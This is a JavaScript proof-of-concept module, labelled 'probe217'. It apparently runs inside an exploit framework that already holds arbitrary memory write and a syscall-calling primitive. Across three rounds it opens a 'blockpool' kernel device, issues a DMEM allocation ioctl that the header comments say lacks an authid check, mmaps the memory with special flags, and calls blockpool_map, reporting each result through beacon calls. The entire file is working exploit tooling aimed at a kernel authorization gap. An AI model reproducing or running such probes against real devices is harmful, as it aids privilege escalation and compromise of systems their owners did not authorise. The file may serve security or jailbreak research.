// probe217 — blockpool DMEM mapping path.
//
//   round 0: blockpool_open(0) -> fd
//   round 1: ioctl(fd, 0x4010a802, stats)
//            ioctl(fd, 0xc020a801, {size=2MiB,...})   (DMEM alloc, no authid check)
//            mmap(0, 2MiB, 0x33, 0x15000001, fd, 0)   (type-0x0b object)
//   round 2: blockpool_map(addr, 2MiB, 3, 0, 0)
const p217_SYS_OPEN = 653;
const p217_SYS_IOCTL = 54;
const p217_SYS_MMAP = 477;
const p217_SYS_MAP = 654;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let p217_stats = 0;
let p217_d = 0;

function p217_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p217_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function poc_prepare() {
  p217_stats = malloc(0x20);
  p217_d = malloc(0x28);
  for (let i = 0; i < 0x20; i++) write8(p217_stats + i, 0);
  for (let i = 0; i < 0x28; i++) write8(p217_d + i, 0);
  write64(p217_d, 0x200000); // size
  write64(p217_d + 8, 0); // start
  write64(p217_d + 16, 0); // end
  write64(p217_d + 24, 0); // pad
  write64(p217_d + 32, 0x10); // ptype
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [{ rax: p217_SYS_OPEN, address: T.syscall_wrapper, args: [0], tag: 'blockpool_open' }];
  }

  if (round === 1) {
    const fd = p217_prev(1);
    beacon('P217_OPEN', `fd=${fd}`);
    return [
      { rax: p217_SYS_IOCTL, address: T.syscall_wrapper, args: [fd === null ? -1 : fd, 0x4010a802, p217_stats], tag: 'stats' },
      { rax: p217_SYS_IOCTL, address: T.syscall_wrapper, args: [fd === null ? -1 : fd, 0xc020a801, p217_d], tag: 'alloc' },
      { rax: p217_SYS_MMAP, address: T.syscall_wrapper, args: [0, 0x200000, 0x33, 0x15000001, fd === null ? -1 : fd, 0], tag: 'mmap' },
    ];
  }

  const stats = p217_prev(1);
  const alloc = p217_prev(2);
  const addr = p217_prev(3);
  beacon('P217_R1', `stats=${stats}|alloc=${alloc}|addr=${addr === null ? 'null' : '0x' + addr.toString(16)}`);
  return [
    { rax: p217_SYS_MAP, address: T.syscall_wrapper, args: [addr === null ? -1 : addr, 0x200000, 3, 0, 0], tag: 'blockpool_map' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 3;
}

function poc_finish() {
  const map_ret = p217_prev(1);
  beacon('P217', `map_ret=${map_ret}`);
}
